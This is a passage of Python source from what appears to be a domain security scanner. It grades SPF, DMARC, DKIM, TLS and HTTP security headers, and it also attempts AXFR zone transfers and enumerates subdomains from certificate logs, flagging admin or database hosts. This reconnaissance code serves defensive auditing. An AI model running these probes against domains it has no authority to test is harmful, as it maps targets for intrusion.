    # inside a macro or an include's hostname, and the qualifier on the final
    # `all` is read from the token itself.
    txt = _txt_values(raw.get("rec_TXT", []))
    spf_records = [t for t in txt if t.lower().replace(" ", "").startswith("v=spf1")]
    spf = {"found": bool(spf_records), "policy": "", "record": None,
           "record_count": len(spf_records), "valid": True,
           "lookup_failed": status.get("rec_TXT") == "error" and not spf_records,
           "notes": []}
    if spf["lookup_failed"]:
        spf["notes"].append("TXT lookup failed — this is not evidence that SPF is absent")
    if len(spf_records) > 1:
        # RFC 7208 §4.5: more than one SPF record is a permerror. Receivers
        # reject the lot, so the domain is unprotected despite "having SPF".
        spf["valid"] = False
        spf["policy"] = "invalid (multiple SPF records — permerror)"
        spf["notes"].append(f"{len(spf_records)} SPF records published; RFC 7208 "
                            f"requires exactly one, so receivers treat SPF as broken")
    if spf_records:
        rec = spf_records[0]
        spf["record"] = rec
        tokens = rec.split()
        allq = next((t for t in reversed(tokens) if t.lower().lstrip("+-~?") == "all"), None)
        redirect = next((t.split("=", 1)[1] for t in tokens
                         if t.lower().startswith("redirect=")), None)
        if spf["valid"]:
            if allq:
                q = allq[0] if allq[0] in "+-~?" else "+"
                spf["policy"] = {"+": "+all (DANGEROUS — authorises any sender)",
                                 "~": "~all (softfail)",
                                 "-": "-all (strict)",
                                 "?": "?all (neutral — no protection)"}[q]
            elif redirect:
                # The effective policy lives in the redirect target. Saying
                # "no policy" here would be wrong.
                spf["policy"] = f"redirect={redirect} (policy defined by that domain)"
                spf["notes"].append("SPF delegates to a redirect target; the "
                                    "effective policy is that domain's")
            else:
                spf["policy"] = "no all mechanism (defaults to neutral)"
    results["email_security"]["spf"] = spf

    # ── DMARC ─────────────────────────────────────────────────────────────
    # A DMARC record must begin with v=DMARC1 (RFC 7489 §6.3). Other TXT records
    # do live at _dmarc (verification tokens, comments), and treating those as a
    # policy was a false positive in both directions.
    def _dmarc_at(answers):
        return [t for t in _txt_values(answers)
                if t.lower().replace(" ", "").startswith("v=dmarc1")]

    dmarc_records = _dmarc_at(raw.get("dmarc", []))
    lookup_failed = status.get("dmarc") == "error"
    found_at, inherited = domain, False

    # Organisational-domain fallback (RFC 7489 §6.6.3). A receiver that finds no
    # record at the exact name queries the organisational domain, so DMARC
    # published at example.com applies to mail from www.example.com. Kumo used to
    # make only the first query, which meant EVERY subdomain scan reported
    # "DMARC missing — spoofing risk" on domains that have DMARC enabled. That
    # is the single worst false negative this module had.
    if not dmarc_records and not lookup_failed:
        for parent in _parent_domains(domain):
            answers, st = dns_query_ex(f"_dmarc.{parent}", "TXT")
            if st == "error":
                lookup_failed = True
                break
            got = _dmarc_at(answers)
            if got:
                dmarc_records, found_at, inherited = got, parent, True
                break

    dmarc = {"found": bool(dmarc_records), "record": None, "policy": "",
             "subdomain_policy": "", "pct": None, "rua": None,
             "record_count": len(dmarc_records), "valid": True,
             "found_at": found_at if dmarc_records else None,
             "inherited": inherited,
             "lookup_failed": lookup_failed and not dmarc_records, "notes": []}
    if len(dmarc_records) > 1:
        # RFC 7489 §6.6.3: multiple records means DMARC is not applied at all.
        dmarc["valid"] = False
        dmarc["policy"] = "invalid (multiple DMARC records — treated as none)"
        dmarc["notes"].append(f"{len(dmarc_records)} DMARC records published; "
                              f"receivers apply no policy when more than one exists")
    if dmarc_records:
        rec = dmarc_records[0]
        tags = _parse_tags(rec)
        dmarc["record"] = rec
        dmarc["rua"] = tags.get("rua")
        p = (tags.get("p") or "").lower()
        sp = (tags.get("sp") or "").lower()
        dmarc["subdomain_policy"] = sp
        if dmarc["valid"]:
            # For an inherited record the policy that actually applies to this
            # name is sp= when present, falling back to p= (RFC 7489 §6.3). A
            # subdomain of a "p=reject; sp=none" domain is NOT protected, and
            # reporting the parent's p= here would overstate its posture.
            effective = (sp or p) if inherited else p
            dmarc["policy"] = {"none": "none (not enforcing)",
                               "quarantine": "quarantine",
                               "reject": "reject (strict)"}.get(
                                   effective, effective or "missing p tag")
            if inherited:
                dmarc["policy"] += f" — inherited from {found_at}"
                dmarc["notes"].append(
                    f"no record at _dmarc.{domain}; policy inherited from the "
                    f"organisational domain {found_at}, which is how receivers "
                    f"evaluate it" + (f" (sp={sp} applies to subdomains)" if sp else ""))
            if not p:
                dmarc["valid"] = False
                dmarc["notes"].append("no p= tag, so the record is ignored by receivers")
        # pct<100 means the policy is only sampled — commonly mistaken for
        # full enforcement.
        if tags.get("pct"):
            try:
                dmarc["pct"] = int(tags["pct"])
                if dmarc["pct"] < 100:
                    dmarc["notes"].append(f"pct={dmarc['pct']}: the policy is applied "
                                          f"to only {dmarc['pct']}% of failing mail")
            except ValueError:
                pass
        if sp and sp == "none" and p in ("quarantine", "reject"):
            dmarc["notes"].append("sp=none: subdomains are NOT protected even though "
                                  "the organisational domain is")
    elif lookup_failed:
        dmarc["notes"].append("DMARC lookup failed — this is not evidence of absence")
    results["email_security"]["dmarc"] = dmarc

    # ── DKIM ──────────────────────────────────────────────────────────────
    # A key is only real if it carries key material. An empty p= tag means the
    # key has been REVOKED (RFC 6376 §3.6.1), which the old "p= appears in the
    # string" test reported as a healthy key.
    dkim = {"found": False, "selector": "", "selectors_found": [],
            "revoked_selectors": [], "selectors_tried": len(DKIM_SELECTORS),
            "notes": []}
    for sel in DKIM_SELECTORS:
        for val in _txt_values(raw.get(f"dkim_{sel}", [])):
            tags = _parse_tags(val)
            if "p" not in tags and "v" not in tags:
                continue
            key = (tags.get("p") or "").strip()
            if key:
                dkim["selectors_found"].append(sel)
            elif "p" in tags:
                dkim["revoked_selectors"].append(sel)
            break
    if dkim["selectors_found"]:
        dkim["found"] = True
        dkim["selector"] = dkim["selectors_found"][0]
    if dkim["revoked_selectors"]:
        dkim["notes"].append("revoked key (empty p=) at: "
                             + ", ".join(dkim["revoked_selectors"]))
    # No note when nothing resolved. Selectors still cannot be enumerated, so
    # absence is still not proof -- that is why DKIM is never reported as
    # missing or scored against the domain. Saying so on every scan of every
    # domain without a known selector was noise rather than information.
    results["email_security"]["dkim"] = dkim

    # ── Transport security and BIMI ───────────────────────────────────────
    mta_sts = [t for t in _txt_values(raw.get("mta_sts", []))
               if t.lower().replace(" ", "").startswith("v=stsv1")]
    tls_rpt = [t for t in _txt_values(raw.get("tls_rpt", []))
               if t.lower().replace(" ", "").startswith("v=tlsrptv1")]
    bimi = [t for t in _txt_values(raw.get("bimi", []))
            if t.lower().replace(" ", "").startswith("v=bimi1")]
    results["email_security"]["mta_sts"] = {"found": bool(mta_sts),
                                            "record": mta_sts[0] if mta_sts else None}
    results["email_security"]["tls_rpt"] = {"found": bool(tls_rpt),
                                            "record": tls_rpt[0] if tls_rpt else None}
    results["email_security"]["bimi"] = {"found": bool(bimi),
                                         "record": bimi[0] if bimi else None}

    # ── Grade ─────────────────────────────────────────────────────────────
    # Scored on what is actually enforced. DKIM is deliberately excluded from
    # the penalty side: its absence cannot be proven by selector guessing, so it
    # can only earn credit, never cost it.
    score = 0
    if spf["found"] and spf["valid"]:
        score += 2
        if spf["policy"].startswith("-all"):
            score += 1
        elif spf["policy"].startswith("+all"):
            score -= 2
    if dmarc["found"] and dmarc["valid"]:
        score += 2
        if dmarc["policy"].startswith("reject"):
            score += 2
        elif dmarc["policy"].startswith("quarantine"):
            score += 1
        if (dmarc["pct"] or 100) < 100:
            score -= 1
    if dkim["found"]:
        score += 1
    if mta_sts:
        score += 1
    results["email_security"]["score"] = score
    results["email_security"]["grade"] = (
        "A" if score >= 8 else "B" if score >= 6 else "C" if score >= 4
        else "D" if score >= 2 else "F")

    # ── SPF DNS-lookup budget, DNSSEC, zone transfer ──────────────────────
    findings = []
    if spf["found"] and spf.get("record"):
        try:
            n, chain = _spf_lookup_count(domain)
            spf["lookups"] = n
            spf["lookup_chain"] = chain[:30]
            if n > 10:
                findings.append({"name": f"SPF needs {n} DNS lookups (limit is 10)", "severity": "medium",
                                 "detail": "Receivers stop after 10 lookups and return PermError, so SPF "
                                           "fails for every message (RFC 7208 4.6.4). Flatten or drop includes."})
        except Exception:
            pass
    try:
        results["dnssec"] = _dnssec_status(domain)
        if results["dnssec"]["state"] == "unsigned":
            findings.append({"name": "DNSSEC not enabled", "severity": "info",
                             "detail": "No DS record at the parent zone: answers for this domain are not signed."})
    except Exception:
        pass
    try:
        ns_hosts = [(a.get("data") or "").rstrip(".") for a in raw.get("rec_NS", []) if a.get("type") == 2]
        results["zone_transfer"] = _axfr_check(domain, ns_hosts[:6])
        for z in results["zone_transfer"]:
            if z["allowed"]:
                findings.append({"name": f"Zone transfer (AXFR) allowed by {z['ns']}", "severity": "high",
                                 "detail": f"{z['ns']} hands the whole zone to anyone: {z['records']} records "
                                           f"in the first message, including every hostname.",
                                 "sample": z.get("sample", [])[:15]})
    except Exception:
        pass
    results["findings"] = findings
    return results


def _spf_lookup_count(domain, _depth=0, _seen=None):
    """
    DNS lookups an SPF evaluation of `domain` costs (RFC 7208 4.6.4).

    include, a, mx, ptr, exists and redirect each cost one, and includes and
    redirects are followed. Returns (count, chain).
    """
    _seen = _seen if _seen is not None else set()
    if domain in _seen or _depth > 10:
        return 0, []
    _seen.add(domain)
    spf = next((t for t in _txt_values(dns_query(domain, "TXT") or [])
                if t.lower().startswith("v=spf1")), None)
    if not spf:
        return 0, []
    count, chain = 0, []
    for tok in spf.split()[1:]:
        t = tok.lstrip("+-~?").lower()
        mech = re.split(r'[:=/]', t, 1)[0]
        if mech in ("include", "redirect"):
            target = t.split(":", 1)[1] if mech == "include" and ":" in t else t.split("=", 1)[-1]
            count += 1
            chain.append(f"{domain} -> {mech}:{target}")
            sub, subchain = _spf_lookup_count(target, _depth + 1, _seen)
            count += sub
            chain += subchain
        elif mech in ("a", "mx", "ptr", "exists"):
            count += 1
            chain.append(f"{domain} -> {mech}")
    return count, chain


def _dnssec_status(domain):
    """signed (DS at the parent and DNSKEY present), partial, or unsigned."""
    ds, st1 = dns_query_ex(domain, "DS")
    key, st2 = dns_query_ex(domain, "DNSKEY")
    has_ds = any(a.get("type") == 43 for a in ds or [])
    has_key = any(a.get("type") == 48 for a in key or [])
    if st1 == "error" and st2 == "error":
        state = "unknown"
    elif has_ds and has_key:
        state = "signed"
    elif has_key:
        state = "partial"   # keys published but no DS: the chain of trust is broken
    else:
        state = "unsigned"
    return {"state": state, "ds": has_ds, "dnskey": has_key}


def _axfr_check(domain, nameservers, timeout=6, port=53):
    """
    Ask each nameserver for a zone transfer (AXFR) over TCP.

    A minimal hand-built query, so no extra dependency. Only the first reply
    message is read: enough to tell "refused" from "here is the zone".
    """
    import struct, random as _rnd
    out = []

    def qname(n):
        return b"".join(bytes([len(p)]) + p.encode() for p in n.strip(".").split(".")) + b"\x00"

    def skip_name(buf, i):
        while True:
            l = buf[i]
            if l == 0:
                return i + 1
            if l & 0xC0 == 0xC0:
                return i + 2
            i += l + 1

    def read_name(buf, i, depth=0):
        labels = []
        while depth < 20:
            l = buf[i]
            if l == 0:
                break
            if l & 0xC0 == 0xC0:
                ptr = ((l & 0x3F) << 8) | buf[i + 1]
                labels.append(read_name(buf, ptr, depth + 1))
                break
            labels.append(buf[i + 1:i + 1 + l].decode("ascii", "replace"))
            i += l + 1
        return ".".join(x for x in labels if x)

    for ns in nameservers:
        res = {"ns": ns, "allowed": False, "records": 0, "sample": []}
        ips = _host_ips(ns)
        if not ips:
            res["error"] = "nameserver does not resolve"
            out.append(res)
            continue
        tid = _rnd.randint(0, 65535)
        msg = struct.pack(">HHHHHH", tid, 0, 1, 0, 0, 0) + qname(domain) + struct.pack(">HH", 252, 1)
        try:
            with socket.create_connection((ips[0], port), timeout=timeout) as s:
                s.sendall(struct.pack(">H", len(msg)) + msg)
                hdr = b""
                while len(hdr) < 2:
                    chunk = s.recv(2 - len(hdr))
                    if not chunk:
                        break
                    hdr += chunk
                if len(hdr) < 2:
                    raise OSError("no reply")
                ln = struct.unpack(">H", hdr)[0]
                buf = b""
                while len(buf) < ln:
                    chunk = s.recv(ln - len(buf))
                    if not chunk:
                        break
                    buf += chunk
            _id, flags, qd, an, _ns, _ar = struct.unpack(">HHHHHH", buf[:12])
            rcode = flags & 0xF
            if rcode == 0 and an > 0:
                res["allowed"] = True
                res["records"] = an
                i = 12
                for _ in range(qd):
                    i = skip_name(buf, i) + 4
                names = set()
                for _ in range(min(an, 200)):
                    nm = read_name(buf, i)
                    i = skip_name(buf, i)
                    rdlen = struct.unpack(">H", buf[i + 8:i + 10])[0]
                    i += 10 + rdlen
                    if nm:
                        names.add(nm)
                res["sample"] = sorted(names)[:40]
            else:
                res["rcode"] = rcode
        except Exception as e:
            res["error"] = str(e)[:60]
        out.append(res)
    return out


# ═══════════════════════════════════════════════════════════════
# MODULE: WHOIS
# ═══════════════════════════════════════════════════════════════

def _whois_socket(domain, timeout=8):
    """Classic WHOIS over port 43 with IANA referral — covers ccTLDs (.tn, etc.)
    that have no RDAP server. Returns parsed dict or None."""
    import socket as _sock
    import re as _re

    def query(server, q):
        s = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
        s.settimeout(timeout)
        try:
            s.connect((server, 43))
            s.sendall((q + "\r\n").encode())
            buf = b""
            while len(buf) < 200000:
                chunk = s.recv(4096)
                if not chunk:
                    break
                buf += chunk
            return buf.decode("utf-8", "ignore")
        finally:
            s.close()

    tld = domain.split(".")[-1]
    # Known whois servers (fallback if IANA referral is missing)
    KNOWN = {
        "tn": "whois.ati.tn", "com": "whois.verisign-grs.com", "net": "whois.verisign-grs.com",
        "org": "whois.pir.org", "io": "whois.nic.io", "co": "whois.nic.co",
        "uk": "whois.nic.uk", "fr": "whois.nic.fr", "de": "whois.denic.de",
        "eu": "whois.eu", "info": "whois.afilias.net", "me": "whois.nic.me",
    }
    server = None
    try:
        ref = query("whois.iana.org", tld)
        m = _re.search(r'(?im)^\s*whois:\s*(\S+)', ref)
        if m:
            server = m.group(1).strip()
    except Exception:
        pass
    if not server:
        server = KNOWN.get(tld)
    if not server:
        return None

    try:
        raw = query(server, domain)
    except Exception:
        return None
    if not raw or len(raw) < 20:
        return None

    def grab(*labels):
        for lab in labels:
            m = _re.search(rf'(?im)^\s*{lab}[.\s]*:\s*(.+?)\s*$', raw)
            if m and m.group(1).strip().lower() not in ("", "n/a", "none"):
                return m.group(1).strip()
        return None

    def grab_all(*labels):
        out = []
        for lab in labels:
            for m in _re.finditer(rf'(?im)^\s*{lab}[.\s]*:\s*(.+?)\s*$', raw):
                v = m.group(1).strip()
                if v and v.lower() not in ("", "n/a"):
                    out.append(v)
        seen, uniq = set(), []
        for v in out:
            if v.lower() not in seen:
                seen.add(v.lower()); uniq.append(v)
        return uniq

    res = {"domain": domain, "source": f"whois ({server})"}
    reg = grab("Registrar", "registrar", "Sponsoring Registrar")
    if reg:
        res["registrar"] = reg
    created = grab("Creation Date", "created", "Registered on", "Domain Registration Date", "Registration Date")
    if created:
        res["registration"] = created[:24]
    expiry = grab("Registry Expiry Date", "Expiration Date", "Expiry Date", "paid-till",
                  "Registrar Registration Expiration Date", "Expiry")
    if expiry:
        res["expiration"] = expiry[:24]
    changed = grab("Updated Date", "last-update", "Last Modified", "changed")
    if changed:
        res["last_changed"] = changed[:24]
    status = grab_all("Domain Status", "status", "Status")
    if status:
        res["status"] = [s.split()[0] for s in status[:6]]
    ns = grab_all("Name Server", "Nameserver", "nserver", "Name servers", "dns")
    if ns:
        res["nameservers"] = [n.split()[0].lower() for n in ns[:8]]
    org = grab("Registrant Organization", "Registrant", "org", "Organization", "owner")
    if org:
        res["entities"] = [{"role": "registrant", "name": org}]

    # days until expiry
    if res.get("expiration"):
        from datetime import datetime as _dt
        for fmt in ("%Y-%m-%dT%H:%M:%S", "%Y-%m-%d", "%d-%b-%Y", "%d.%m.%Y", "%Y.%m.%d"):
            try:
                exp = _dt.strptime(res["expiration"][:len(_dt.now().strftime(fmt))], fmt)
                res["days_until_expiry"] = (exp - _dt.now()).days
                break
            except Exception:
                continue

    # Consider it a success only if we extracted something meaningful
    if any(k in res for k in ("registrar", "registration", "expiration", "nameservers", "status")):
        return res
    return None


def scan_whois(domain):
    results = {}
    r = req(f"https://rdap.org/domain/{domain}", timeout=15)
    if r:
        try:
            data = r.json()
            results["domain"] = data.get("ldhName", domain)
            results["status"] = [s.split()[-1] for s in data.get("status", [])[:4]]

            for ev in data.get("events", []):
                act, dt = ev.get("eventAction", ""), ev.get("eventDate", "")[:10]
                if act in ("registration", "expiration", "last changed"):
                    results[act.replace(" ", "_")] = dt
                    if act == "expiration":
                        try:
                            results["days_until_expiry"] = (datetime.strptime(dt, "%Y-%m-%d") - datetime.now()).days
                        except Exception:
                            pass

            ns = [n.get("ldhName", "") for n in data.get("nameservers", []) if n.get("ldhName")]
            results["nameservers"] = ns

            entities = []
            for ent in data.get("entities", []):
                roles = ent.get("roles", [])
                vcard = ent.get("vcardArray", [None, []])[1] if ent.get("vcardArray") else []
                for item in vcard:
                    if item[0] == "fn":
                        entities.append({"role": roles[0] if roles else "unknown", "name": item[3]})
            results["entities"] = entities
            if any(results.get(k) for k in ("registration", "expiration", "nameservers", "status", "entities")):
                results["source"] = "RDAP"
                return results
        except Exception:
            pass

    # RDAP failed or was empty (common for ccTLDs like .tn) → fall back to WHOIS:43
    w = _whois_socket(domain)
    if w:
        return w
    return {"error": "WHOIS/RDAP lookup failed (no RDAP server and port 43 unreachable)"}


# ═══════════════════════════════════════════════════════════════
# MODULE: SSL
# ═══════════════════════════════════════════════════════════════

def _tls_protocol_support(host, port=443, timeout=6):
    """
    {version: accepted | refused | untested} for TLS 1.0 to 1.3.

    "untested" means the local OpenSSL build cannot offer that version at all
    (many distributions compile TLS 1.0/1.1 out), so nothing is claimed.
    """
    out = {}
    versions = [("TLSv1", getattr(ssl.TLSVersion, "TLSv1", None)),
                ("TLSv1.1", getattr(ssl.TLSVersion, "TLSv1_1", None)),
                ("TLSv1.2", getattr(ssl.TLSVersion, "TLSv1_2", None)),
                ("TLSv1.3", getattr(ssl.TLSVersion, "TLSv1_3", None))]
    for name, ver in versions:
        if ver is None:
            out[name] = "untested"
            continue
        try:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            if name in ("TLSv1", "TLSv1.1"):
                try:
                    ctx.set_ciphers("DEFAULT:@SECLEVEL=0")
                except ssl.SSLError:
                    pass
            ctx.minimum_version = ver
            ctx.maximum_version = ver
        except (ValueError, ssl.SSLError):
            out[name] = "untested"
            continue
        try:
            with socket.create_connection((host, port), timeout=timeout) as sock:
                with ctx.wrap_socket(sock, server_hostname=host) as s:
                    out[name] = "accepted" if s.version() == name else "refused"
        except ssl.SSLError as e:
            msg = str(e).upper()
            out[name] = "untested" if ("NO_PROTOCOLS_AVAILABLE" in msg or "NO PROTOCOLS AVAILABLE" in msg
                                       or "UNSUPPORTED_PROTOCOL" in msg and "ALERT" not in msg
                                       and "VERSION" not in msg) else "refused"
        except (OSError, socket.timeout):
            out[name] = "refused"
    return out


def scan_ssl(domain):
    # A security scanner must still be able to inspect a certificate that fails
    # validation — self-signed, expired, or hostname-mismatched certs are
    # findings in themselves, not reasons to give up. We therefore try a strict
    # handshake first and, if it fails, retry unverified and record WHY.
    validation_error = None
    cert = cipher = proto = None
    try:
        ctx = ssl.create_default_context()
        with ctx.wrap_socket(socket.socket(), server_hostname=domain) as s:
            s.settimeout(10)
            s.connect((domain, 443))
            cert = s.getpeercert()
            cipher = s.cipher()
            proto = s.version()
    except Exception as e:
        validation_error = str(e)
        try:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            with ctx.wrap_socket(socket.socket(), server_hostname=domain) as s:
                s.settimeout(10)
                s.connect((domain, 443))
                cipher = s.cipher()
                proto = s.version()
                der = s.getpeercert(binary_form=True)
            # Parse the DER we just retrieved without validation
            cert = {}
            try:
                import tempfile
                with tempfile.NamedTemporaryFile("w", suffix=".pem", delete=False) as fh:
                    fh.write(ssl.DER_cert_to_PEM_cert(der))
                    pem_path = fh.name
                cert = ssl._ssl._test_decode_cert(pem_path)
                os.unlink(pem_path)
            except Exception:
                cert = {}
        except Exception as e2:
            return {"error": f"TLS handshake failed: {str(e2)[:120]}"}

    try:
        cert = cert or {}
        subj = dict(x[0] for x in cert.get("subject", ()))
        iss = dict(x[0] for x in cert.get("issuer", ()))
        sans = [v for t, v in cert.get("subjectAltName", ()) if t == "DNS"]

        days_left = None
        try:
            exp = datetime.strptime(cert.get("notAfter", ""), "%b %d %H:%M:%S %Y %Z")
            days_left = (exp - datetime.now()).days
        except Exception:
            pass

        # Turn validation failures into explicit, reportable issues
        issues = []
        if validation_error:
            ve = validation_error.lower()
            if "self-signed" in ve or "self signed" in ve:
                issues.append({"issue": "Self-signed certificate", "severity": "high"})
            elif "expired" in ve or "certificate_expired" in ve:
                issues.append({"issue": "Certificate expired", "severity": "high"})
            elif "hostname mismatch" in ve or "doesn't match" in ve:
                issues.append({"issue": "Hostname mismatch", "severity": "high"})
            elif "unable to get local issuer" in ve or "unable to verify" in ve:
                issues.append({"issue": "Incomplete certificate chain / untrusted issuer", "severity": "medium"})
            else:
                issues.append({"issue": f"Certificate validation failed: {validation_error[:80]}",
                               "severity": "medium"})
        if days_left is not None:
            if days_left < 0:
                issues.append({"issue": f"Certificate expired {abs(days_left)} days ago", "severity": "high"})
            elif days_left < 30:
                issues.append({"issue": f"Certificate expires in {days_left} days", "severity": "medium"})
        if proto in ("TLSv1", "TLSv1.1", "SSLv3"):
            issues.append({"issue": f"Obsolete protocol negotiated ({proto})", "severity": "high"})

        # The handshake above picks the NEWEST protocol both sides speak, so a
        # server that still accepts TLS 1.0 next to TLS 1.3 looked clean. Offer
        # each old version on its own and see whether the server takes it.
        protocols = _tls_protocol_support(domain)
        for ver, state in protocols.items():
            if state == "accepted" and ver in ("TLSv1", "TLSv1.1"):
                issues.append({"issue": f"Server still accepts {ver.replace('TLSv1', 'TLS 1.0') if ver == 'TLSv1' else 'TLS 1.1'}",
                               "severity": "medium"})

        return {
            "protocols": protocols,
            "common_name": subj.get("commonName", "N/A"),
            "issuer": iss.get("organizationName", "N/A"),
            "issuer_cn": iss.get("commonName", "N/A"),
            "valid_from": cert.get("notBefore", ""),
            "valid_until": cert.get("notAfter", ""),
            "days_left": days_left,
            "sans": sans,
            "wildcards": [s for s in sans if s.startswith("*.")],
            "serial": cert.get("serialNumber", ""),
            "valid": validation_error is None,
            "validation_error": validation_error[:160] if validation_error else None,
            "issues": issues,
            "protocol": proto,
            "cipher": cipher[0] if cipher else "",
            "cipher_bits": cipher[2] if cipher else 0,
        }
    except Exception as e:
        return {"error": str(e)}


# ═══════════════════════════════════════════════════════════════
# MODULE: CRTSH (subdomains)
# ═══════════════════════════════════════════════════════════════

def scan_crtsh(domain):
    data = _crtsh_entries(domain)
    if data is None:
        return {"subdomains": [], "error": "crt.sh unavailable"}

    subs = set()
    for entry in data:
        for name in entry.get("name_value", "").split("\n"):
            name = name.strip().lower().lstrip("*.")
            if name and name != domain and name.endswith(f".{domain}"):
                subs.add(name)

    subs = sorted(subs)

    # Resolve top 60
    resolved = []
    def check(sub):
        try:
            r2 = socket.getaddrinfo(sub, None, socket.AF_INET, socket.SOCK_STREAM)
            return {"subdomain": sub, "ip": r2[0][4][0], "alive": True}
        except Exception:
            return {"subdomain": sub, "ip": "-", "alive": False}

    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
        resolved = list(ex.map(check, subs[:60]))

    sensitive_prefixes = ["admin", "api", "dev", "staging", "stg", "test", "vpn", "mail", "ftp",
                          "db", "database", "jenkins", "gitlab", "jira", "internal", "intranet",
                          "portal", "grafana", "kibana", "elastic", "mongo", "redis", "backup",
                          "old", "legacy", "beta", "uat", "phpmyadmin", "cpanel", "webmail",
                          "sso", "auth", "login", "docker", "k8s"]
    sensitive = [s for s in subs if s.replace(f".{domain}", "").split(".")[0] in sensitive_prefixes]

    return {"subdomains": subs, "resolved": resolved, "sensitive": sensitive, "total": len(subs)}


# ═══════════════════════════════════════════════════════════════
# MODULE: HEADERS
# ═══════════════════════════════════════════════════════════════

def _grade_security_headers(h, https=True):
    """
    Grade security headers on their VALUES, not just their presence.

    The old check passed any header that existed: HSTS with max-age=0 (which
    switches HSTS off), a CSP of "default-src *", or X-XSS-Protection: 1 (a
    legacy filter current guidance says to disable) all counted as passes.
    Each entry: header, value, present, status (pass | weak | missing | info),
    issue, severity, description, scored.
    """
    get = lambda n: h.get(n)
    out = []

    def add(name, desc, sev, status, issue="", scored=True):
        out.append({"header": name, "value": get(name), "present": get(name) is not None,
                    "description": desc, "severity": sev, "status": status,
                    "issue": issue, "scored": scored})

    csp = get("Content-Security-Policy") or ""
    csp_l = csp.lower()

    # HSTS
    v = get("Strict-Transport-Security")
    if v is None:
        add("Strict-Transport-Security", "HSTS: force HTTPS", "high",
            "missing" if https else "info", "" if https else "not sent over plain HTTP (expected)",
            scored=https)
    else:
        m = re.search(r'max-age\s*=\s*"?(\d+)', v, re.I)
        age = int(m.group(1)) if m else 0
        if age == 0:
            add("Strict-Transport-Security", "HSTS: force HTTPS", "high", "weak", "max-age=0 turns HSTS off")
        elif age < 15552000:
            add("Strict-Transport-Security", "HSTS: force HTTPS", "high", "weak",
                f"max-age={age} is under 6 months (15552000)")
        else:
            add("Strict-Transport-Security", "HSTS: force HTTPS", "high", "pass",
                "" if "includesubdomains" in v.lower() else "no includeSubDomains")

    # CSP
    if not csp:
        add("Content-Security-Policy", "CSP: limits where scripts can load from", "high", "missing")
    else:
        problems = []
        dirs = {d.strip().split(" ")[0]: d.strip() for d in csp_l.split(";") if d.strip()}
        src = dirs.get("script-src") or dirs.get("default-src") or ""
        if not src:
            problems.append("no script-src or default-src")
        else:
            if "'unsafe-inline'" in src and "nonce-" not in src and "sha256-" not in src and "'strict-dynamic'" not in src:
                problems.append("'unsafe-inline' scripts allowed")
            if "'unsafe-eval'" in src:
                problems.append("'unsafe-eval' allowed")
            if re.search(r'(^|\s)(\*|https?:|data:)(\s|$)', src.split(" ", 1)[-1] if " " in src else ""):
                problems.append("wildcard or scheme-only script source")
        if "report-only" in csp_l:
            problems.append("report-only")
        add("Content-Security-Policy", "CSP: limits where scripts can load from", "high",
            "weak" if problems else "pass", "; ".join(problems))

    # Clickjacking: X-Frame-Options or CSP frame-ancestors
    xfo = get("X-Frame-Options")
    if "frame-ancestors" in csp_l:
        add("X-Frame-Options", "Clickjacking protection", "medium", "pass",
            "covered by CSP frame-ancestors" if xfo is None else "")
    elif xfo is None:
        add("X-Frame-Options", "Clickjacking protection", "medium", "missing")
    elif xfo.strip().upper() in ("DENY", "SAMEORIGIN"):
        add("X-Frame-Options", "Clickjacking protection", "medium", "pass")
    else:
        add("X-Frame-Options", "Clickjacking protection", "medium", "weak",
            f"'{xfo}' is not DENY or SAMEORIGIN (ALLOW-FROM is ignored by browsers)")

    v = get("X-Content-Type-Options")
    add("X-Content-Type-Options", "MIME sniffing prevention", "medium",
        "missing" if v is None else ("pass" if v.strip().lower() == "nosniff" else "weak"),
        "" if v is None or v.strip().lower() == "nosniff" else f"'{v}' should be nosniff")

    v = get("Referrer-Policy")
    if v is None:
        add("Referrer-Policy", "Referrer leakage control", "medium", "missing")
    else:
        bad = v.strip().lower().split(",")[-1].strip() in ("unsafe-url", "no-referrer-when-downgrade")
        add("Referrer-Policy", "Referrer leakage control", "medium", "weak" if bad else "pass",
            f"'{v}' sends full URLs to other sites" if bad else "")

    v = get("Permissions-Policy")
    add("Permissions-Policy", "Browser feature restrictions", "low",
        "missing" if v is None else "pass")

    # X-XSS-Protection: the filter is gone from modern browsers and could be
    # abused; OWASP says leave it off or send 0. Absence is fine.
    v = get("X-XSS-Protection")
    if v is None or v.strip().startswith("0"):
        add("X-XSS-Protection", "Legacy XSS filter (should be off)", "info", "pass",
            "" if v else "not set (recommended)", scored=False)
    else:
        add("X-XSS-Protection", "Legacy XSS filter (should be off)", "low", "weak",
            "legacy filter enabled; send 0 or remove it", scored=False)

    v = get("Cross-Origin-Opener-Policy")
    add("Cross-Origin-Opener-Policy", "Browsing context isolation", "low",
        "missing" if v is None else "pass")
    v = get("Cross-Origin-Resource-Policy")
    add("Cross-Origin-Resource-Policy", "Cross-origin resource control", "low",
        "missing" if v is None else "pass", scored=False)
    # COEP breaks most sites that embed third-party content; informational only
    v = get("Cross-Origin-Embedder-Policy")
    add("Cross-Origin-Embedder-Policy", "Cross-origin embedding control", "info",
        "info" if v is None else "pass", "only needed for cross-origin isolation" if v is None else "",
        scored=False)
    return out


def scan_headers(domain):
    if not HAS_REQUESTS:
        return {"error": "requests required"}

    resp = None
    for scheme in ["https", "http"]:
        try:
            resp = requests.get(f"{scheme}://{domain}", timeout=10, allow_redirects=True,
                                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
            break
        except Exception:
            continue
    if not resp:
        return {"error": "cannot connect"}

    h = resp.headers
    header_results = _grade_security_headers(h, https=resp.url.startswith("https://"))
    scored = [x for x in header_results if x["scored"]]
    passed = sum(1 for x in scored if x["status"] == "pass")
    weak = sum(1 for x in scored if x["status"] == "weak")
    # a weak header earns half credit: it is there, but configured to do less
    score = ((passed + 0.5 * weak) / len(scored)) * 100 if scored else 0
    checks = scored
    grade = "F"
    for threshold, g in [(80, "A"), (60, "B"), (40, "C"), (20, "D")]:
        if score >= threshold:
            grade = g
            break

    disclosure = []
    for hdr_name in ["Server", "X-Powered-By", "X-AspNet-Version", "X-AspNetMvc-Version", "X-Generator"]:
        v = h.get(hdr_name)
        if v:
